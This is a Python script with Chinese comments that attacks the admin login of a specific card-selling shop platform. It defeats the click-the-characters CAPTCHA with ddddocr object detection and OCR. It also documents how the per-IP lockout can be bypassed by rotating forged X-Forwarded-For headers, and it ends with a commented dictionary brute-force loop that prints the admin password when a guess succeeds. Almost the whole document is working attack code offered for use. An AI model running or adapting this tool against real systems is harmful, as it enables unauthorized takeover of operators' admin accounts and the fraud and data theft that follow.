# 粤栋SUP发卡系统 admin 点选汉字验证码破解
# 坐标基准 = identity: 服务端按图片原生 320x160 像素坐标校验, 无缩放/无y翻转/无偏移
# 流程: GET /api/captcha?mode=click -> {captcha_id, captcha_img(base64 dataURL), captcha_instruction(两个目标汉字,顿号分隔), captcha_width:320, captcha_height:160}
#       POST /api/captcha/verify {captcha_id, clicks:[{x,y},{x,y}]} -> {code:0, data:{captcha_token}}
#       captcha_token 格式 "verified:<32位随机串>", 登录时 captcha_code 直接填该串
# 登录: POST /api/admin/login {username,password,captcha_id,captcha_code}
#       失败顺序: 验证码错->"验证码错误"; 账号密码错->"账号或密码错误"; 无用户枚举
# 锁定绕过: 服务端把 X-Forwarded-For 当客户端IP做失败计数(6次/IP封3小时), 轮换随机XFF即可无限凭据强度验证

import ddddocr, json, base64, io, time, requests
from PIL import Image
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"
ocr = ddddocr.DdddOcr(show_ad=False)
det = ddddocr.DdddOcr(det=True, show_ad=False)

def solve(base_url):
    s = requests.Session(); s.headers.update({"User-Agent": UA})
    cap = s.get(base_url + "/api/captcha?mode=click", timeout=15).json()
    d = cap['data']
    img = base64.b64decode(d['captcha_img'].split(',',1)[1])
    im = Image.open(io.BytesIO(img)); W,H = im.size
    targets = list(d['captcha_instruction'].replace('、',''))
    boxes = det.detection(img)
    found = {}
    for b in boxes:
        x1,y1,x2,y2 = b
        crop = im.crop((max(0,x1-3),max(0,y1-3),min(W,x2+3),min(H,y2+3)))
        buf = io.BytesIO(); crop.save(buf, format='PNG')
        ch = ocr.classification(buf.getvalue())
        found[ch] = ((x1+x2)/2.0, (y1+y2)/2.0)   # 直接像素中心, identity
    clicks = [found[tg] for tg in targets if tg in found]
    if len(clicks) != len(targets): return None  # OCR误识别, 换一张重试
    r = s.post(base_url + "/api/captcha/verify",
        json={"captcha_id": d['captcha_id'], "clicks": [{"x":round(c[0],1),"y":round(c[1],1)} for c in clicks]}, timeout=15).json()
    if r.get('code')==0:
        return d['captcha_id'], r['data']['captcha_token']
    return None

# === 登录IP锁定 XFF 绕过（rate-limit-validate control）===
# 前置: admin 登录接口 POST /api/admin/login, body {"username":"admin","password":"<猜>","captcha_id":"...","captcha_code":"verified:<32位串>"}
# 锁定机制: 服务端把 X-Forwarded-For 当作客户端IP做失败计数, 6次失败/IP 封禁3小时
# 绕过: 每5~6次失败换一个随机 X-Forwarded-For 值, 即可无限凭据强度验证(永不触发永久锁定)
# 对照判据:
#   无XFF头(真实IP被封后): HTTP 429 {"code":1,"msg":"该IP已被封禁，请3小时后再试"}
#   带新XFF(如 1.2.3.4):   HTTP 200 {"code":1,"msg":"验证码错误"}   <- 不再是429即绕过成立
#   X-Real-IP / Client-IP 无效(仍返回429)
#
# 爆破骨架:
# import random
# for i, pwd in enumerate(dictionary):
#     if i % 5 == 0:                       # 每5次换一个XFF, 留1次余量
#         xff = "%d.%d.%d.%d" % (random.randint(1,223), random.randint(0,255), random.randint(0,255), random.randint(1,254))
#     cid, tok = solve(base)               # 每次换验证码(点选破解)
#     r = requests.post(base + "/api/admin/login", json={"username":"admin","password":pwd,
#         "captcha_id":cid, "captcha_code":tok}, headers={"User-Agent":UA, "X-Forwarded-For":xff})
#     if r.status_code == 200 and r.json().get('msg') == "账号或密码错误":
#         continue                         # 口令错, 继续
#     if r.status_code == 200 and "token" in r.text:
#         print("HIT", pwd); break         # 登录成功
#     if r.status_code == 429:
#         print("额度耗尽, 需换XFF");       # 理论上循环到 i%5==0 已换, 一般不会出现